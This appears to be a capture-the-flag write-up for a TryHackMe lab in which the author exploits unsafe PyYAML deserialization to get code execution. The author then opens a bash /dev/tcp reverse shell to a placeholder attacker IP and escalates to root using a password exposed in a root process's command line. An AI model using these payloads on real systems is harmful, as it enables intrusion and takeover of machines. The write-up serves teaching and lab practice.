# TryHackMe — Beach Bar | Write-up

Hi there!

A new easy challenge on TryHackMe called **Beach Bar**! This one is a simple web exploitation challenge combined with Linux privilege escalation.

**Room:** [Beach Bar - TryHackMe](link)

### Requirements

- Understanding of serialization and deserialization.
- Basic knowledge of Python and YAML.
- Basic Linux privilege escalation techniques, especially process running on the server .

Let's get started!

## 1. Initial Access — Exploring the Website

First, let's open the target website in our browser and see what we can find.

We are greeted with a login page.

Before trying anything complicated, I decided to inspect the page source code to see if there was anything interesting hidden in the HTML.

And guess what? I found this comment:

```html
<!--
staff note: the demo DJ login is still enabled for the soft opening.
dj / dj  -- swap this before the season starts (ticket BAR-7)
-->
```

Well, that's convenient!

The developer left the demo credentials directly inside the HTML source code.

So, let's try them:

```text
Username: dj
Password: dj
```

And we're in!

## 2. Identifying the Vulnerability — YAML Deserialization

After logging in, we notice two interesting functionalities:

- Import
- Export

The import functionality allows us to provide YAML content, which the application then converts into a Python object.

This immediately caught my attention because unsafe YAML deserialization in Python can lead to Remote Code Execution (RCE).

### What is serialization and deserialization?

Before continuing, let's understand these two concepts.

**Serialization** is the process of converting an object (a complex data structure) into a format that can be stored or transmitted, such as JSON or YAML.

**Deserialization** is the opposite process: taking that serialized data and converting it back into an object that the application can use.

For example, imagine we have this Python object:

```python
user = {
    "username": "dj",
    "role": "admin"
}
```

We can serialize it into YAML:

```yaml
username: dj
role: admin
```

The application can then deserialize this YAML content and reconstruct the original Python object.

The problem appears when an application uses an unsafe deserialization method that allows specially crafted YAML data to invoke Python objects or functions.

This can potentially lead to arbitrary code execution!

### Finding the vulnerability

I started searching for Python YAML deserialization vulnerabilities and came across a particularly interesting feature of PyYAML.

It supports special YAML tags such as:

```yaml
!!python/object/apply
```

When used with an unsafe loader, this tag can invoke Python functions.

For example, we can use `os.system` to execute a system command:

```yaml
!!python/object/apply:os.system
- "id"
```

If the application is vulnerable, this payload executes the `id` command on the server.

One interesting detail: `os.system()` returns the command's exit status, not its standard output. So, the application might return a number rather than displaying the actual command output.

This is enough to confirm that we have a potential code execution vulnerability.

## 3. Getting a Reverse Shell

Since we can execute system commands, the next step is to establish a reverse shell.

First, open another terminal on your attacking machine and start a Netcat listener:

```bash
nc -lvnp 4444
```

Then, submit the following YAML payload through the import functionality:

```yaml
!!python/object/apply:os.system
- "bash -c 'bash -i >& /dev/tcp/<ATTACKER-IP>/4444 0>&1'"
```

Replace `<ATTACKER-IP>` with your TryHackMe VPN IP address.

If everything works correctly, you should receive a connection on your Netcat listener.

And there we go! We have access to the machine and can start exploring the target.

## 4. Getting the User Flag

Now that we have a shell, let's look for the user flag.

I used the following command:

```bash
find / -name "user.txt" 2>/dev/null
```

This searches the filesystem for a file named `user.txt` while hiding permission errors.

Once we find its location, we can read it:

```bash
cat /path/to/user.txt
```

And we have our first flag!

## 5. Privilege Escalation — Finding the Root Password

Now comes the interesting part: getting root access.

As usual, I started with some basic Linux privilege escalation checks.

First, let's check our sudo permissions:

```bash
sudo -l
```

Then, let's look for SUID binaries:

```bash
find / -perm -4000 2>/dev/null
```

I also checked the scheduled tasks and cron configurations:

```bash
cat /etc/crontab
ls -la /etc/cron*
```

But nothing particularly interesting showed up.

I continued investigating running processes and other background services.

Eventually, I ran:

```bash
ps aux
```

This command displays running processes, including their owners, resource usage, and command-line arguments.

And that's when I noticed something very interesting:

```text
root  617  0.0  0.2  20176 11712 ?  Ss  09:37  0:00
/opt/beach-bar/venv/bin/python
/opt/beach-bar/jukeboxd/jukeboxd.py
--stream-pass SunsetSpritz2024!
--bitrate 320k
```

Look at that!

We have a Python process running as **root**, and its command-line arguments contain something that looks like a password:

```text
SunsetSpritz2024!
```

I immediately wondered whether this could be the root password.

So, instead of spending more time looking for complicated privilege escalation techniques, I decided to try it directly.

## 6. Getting Root Access

Let's switch to the root account:

```bash
su root
```

Enter the password we discovered:

```text
Password: SunsetSpritz2024!
```

Then, check our current user:

```bash
whoami
```

Result:

```text
root
```

And boom! We are root!

The final flag is located at:

```bash
/root/root.txt
```

Read it:

```bash
cat /root/root.txt
```

And that's it! We have both flags.

## 7. Understanding the Vulnerable Process

Before finishing, I wanted to understand why that process was running with a password directly in its command-line arguments.

I managed to find the Python script:

```python
#!/usr/bin/env python3

import argparse
import time

NOW_PLAYING = [
    "Khruangbin - Maria Tambien",
    "Men I Trust - Show Me How",
    "Crumb - Locket",
    "Mac DeMarco - Chamber of Reflection",
]


def main():
    parser = argparse.ArgumentParser(
        description="Beach Bar jukebox streamer"
    )

    parser.add_argument(
        "--stream-pass",
        required=True,
        help="stream backend password"
    )

    parser.add_argument(
        "--bitrate",
        default="320k"
    )

    args = parser.parse_args()

    i = 0

    while True:
        track = NOW_PLAYING[i % len(NOW_PLAYING)]
        i += 1
        time.sleep(30)


if __name__ == "__main__":
    main()
```

Let's understand what's happening here.

The script uses Python's `argparse` library to accept command-line arguments.

One of these arguments is:

```python
parser.add_argument(
    "--stream-pass",
    required=True,
    help="stream backend password"
)
```

This means the script expects a password to be provided when it starts.

The problem is that the password is passed directly as a command-line argument.

On Linux, process information can expose command-line arguments through tools such as `ps aux` and `/proc`.

Since this process is running as root, its command line reveals a sensitive credential that can potentially be reused to access the root account.

The rest of the script simply cycles through the `NOW_PLAYING` list using an infinite `while True` loop, sleeping for 30 seconds between iterations.

The important lesson here is that **sensitive information should never be exposed through process arguments**, especially when those arguments can be read by other users on the system.

---

## Conclusion

A simple reminder that sometimes privilege escalation doesn't require complicated techniques. Good enumeration and knowing where to look can be enough!

I hope you found this write-up helpful.

See you in the next one!
